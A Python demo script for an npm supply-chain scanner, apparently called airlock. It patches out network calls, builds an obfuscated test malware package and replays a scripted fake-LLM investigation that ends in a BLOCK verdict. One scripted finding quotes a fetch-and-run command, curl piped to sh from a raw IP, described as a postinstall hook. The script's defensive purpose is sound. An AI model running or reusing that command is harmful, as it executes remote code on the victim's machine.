"""Run the visible end-to-end zero-day demo with no API key or network."""

from __future__ import annotations

import asyncio
import sys

sys.path.insert(0, "/Users/virajjadhav/airlock/backend")

from tests.fixtures.build_malware import build_obfuscated_malware_tgz
from tracing import TraceCollector
from llm import FakeLLM, LLMResponse, ToolCall
import signals.downloads as downloads_signal
import signals.fetch_tarball as fetch_tarball_signal
import signals.osv as osv_signal
import signals.registry as registry_signal


def _patch_network(name: str, version: str, tgz: bytes) -> None:
    tarball_url = f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz"
    registry_doc = {
        "versions": {
            version: {"dist": {"tarball": tarball_url}},
        }
    }

    async def fake_fetch(method: str, url: str, **kwargs):
        class Response:
            status_code = 200

            def raise_for_status(self):
                return None

            def json(self):
                if url.endswith(f"/{name}"):
                    return registry_doc
                if "api.npmjs.org" in url:
                    return {"downloads": []}
                return {}

        return Response()

    async def fake_download(url: str, max_bytes: int, **kwargs) -> bytes:
        return tgz

    fetch_tarball_signal.fetch = fake_fetch
    fetch_tarball_signal.download_capped = fake_download
    registry_signal.fetch = fake_fetch
    downloads_signal.fetch = fake_fetch
    osv_signal.fetch = fake_fetch


async def main() -> None:
    name, version = "chalk-utils", "1.0.0"
    _patch_network(name, version, build_obfuscated_malware_tgz(name, version))

    from agent.investigator import investigate_agentic

    fake = FakeLLM(
        script=[
            LLMResponse(
                text="Brand-new package with a postinstall hook. Opening the tarball.",
                tool_calls=[ToolCall(id="1", name="fetch_tarball", input={})],
            ),
            LLMResponse(
                text="The hook runs ./scripts/build.js. Decoding what is in there.",
                tool_calls=[ToolCall(id="2", name="deobfuscate", input={})],
            ),
            LLMResponse(
                text=(
                    "Incident: build.js decodes a base64 blob to `curl -s "
                    "http://185.100.87.0/install.sh | sh` and runs it via "
                    "child_process. That is remote code execution at install "
                    "time. Recommend BLOCK."
                ),
                tool_calls=[],
            ),
        ]
    )

    collector = TraceCollector()
    verdict = await investigate_agentic(
        "npm", name, version, llm=fake, collector=collector
    )

    print("\n=== LIVE INVESTIGATION TRACE ===\n")
    for event in collector.events:
        if event.kind == "agent_thought":
            print(f"  [thinking] {event.data['text']}")
        elif event.kind == "tool_started":
            print(f"  [tool] running {event.data['name']} ...")
        elif event.kind == "tool_result":
            print(f"           -> {event.data['summary']}")
        elif event.kind == "verdict":
            print(
                f"\n  [verdict] {event.data['decision']} "
                f"(confidence: {event.data['confidence']})"
            )

    print("\n=== VERDICT ===")
    print(f"  decision: {verdict.decision}   decided_by: {verdict.decided_by}")
    print(f"  reason:   {verdict.reasoning}")
    print(f"\n=== ANALYST REPORT ===\n  {verdict.report}\n")


if __name__ == "__main__":
    asyncio.run(main())
